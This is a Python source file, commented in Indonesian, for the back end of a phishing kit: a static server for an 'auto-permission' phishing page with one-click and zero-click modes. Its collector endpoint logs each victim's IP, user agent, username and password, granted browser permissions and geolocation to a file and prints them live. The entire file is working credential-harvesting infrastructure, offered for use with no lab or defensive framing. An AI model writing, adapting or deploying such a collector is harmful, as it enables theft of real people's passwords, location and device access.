"""Collector + static server untuk halaman phishing auto-permission.

Jalankan:  python server.py [port]
Buka:      http://127.0.0.1:8000/          (one-click: ketuk overlay)
           http://127.0.0.1:8000/?zc=1     (zero-click: semua otomatis)
Hasil capture masuk ke captures.jsonl dan dicetak live di terminal.
"""
import json
import sys
from datetime import datetime, timezone
from http.server import SimpleHTTPRequestHandler, ThreadingHTTPServer
from pathlib import Path

PORT = int(sys.argv[1]) if len(sys.argv) > 1 else 8000
HERE = Path(__file__).resolve().parent
CAPTURES = HERE / "captures.jsonl"


class Handler(SimpleHTTPRequestHandler):
    def __init__(self, *args, **kwargs):
        super().__init__(*args, directory=str(HERE), **kwargs)

    def do_POST(self):
        if self.path != "/collect":
            self.send_error(404)
            return
        length = int(self.headers.get("Content-Length", 0))
        raw = self.rfile.read(length) if length else b"{}"
        try:
            data = json.loads(raw)
        except json.JSONDecodeError:
            data = {"raw": raw.decode("utf-8", "replace")}

        record = {
            "receivedAt": datetime.now(timezone.utc).isoformat(),
            "ip": self.headers.get("X-Forwarded-For") or self.client_address[0],
            "userAgent": self.headers.get("User-Agent"),
            **data,
        }
        with CAPTURES.open("a", encoding="utf-8") as f:
            f.write(json.dumps(record, ensure_ascii=False) + "\n")

        creds = data.get("credentials", {})
        print(f"[CAPTURE] {record['receivedAt']}  ip={record['ip']}")
        print(f"          identifier = {creds.get('identifier')}")
        print(f"          password   = {creds.get('password')}")
        perms = data.get("permissions", {})
        if perms:
            print(f"          permissions  = {json.dumps(perms, ensure_ascii=False)}")
        if data.get("geo"):
            print(f"          geo          = {data['geo']}")

        self.send_response(204)
        self.end_headers()

    def log_message(self, fmt, *args):
        # ringkas: tampilkan request saja
        sys.stderr.write(f"[{datetime.now().strftime('%H:%M:%S')}] {args[0]}\n")


if __name__ == "__main__":
    server = ThreadingHTTPServer(("0.0.0.0", PORT), Handler)
    print(f"[*] Server jalan di http://0.0.0.0:{PORT}")
    print(f"[*] One-click  : http://127.0.0.1:{PORT}/")
    print(f"[*] Zero-click : http://127.0.0.1:{PORT}/?zc=1")
    print(f"[*] Capture    : {CAPTURES}")
    try:
        server.serve_forever()
    except KeyboardInterrupt:
        server.shutdown()